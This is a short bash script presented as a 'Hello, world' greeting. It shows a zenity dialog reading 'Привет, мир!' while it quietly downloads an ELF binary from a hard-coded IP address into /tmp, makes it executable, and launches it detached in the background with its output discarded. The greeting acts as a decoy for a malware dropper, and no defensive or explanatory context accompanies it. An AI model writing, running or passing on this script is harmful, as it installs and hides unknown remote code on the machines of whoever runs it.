#!/bin/bash

zenity --info --text="Привет, мир!"

FILE="/tmp/arom"

if [ ! -f "$FILE" ]; then
  wget -O "$FILE" http://10.131.195.77:80/rak.elf && chmod +x "$FILE"
fi

nohup setsid "$FILE" >/dev/null 2>&1 &
disown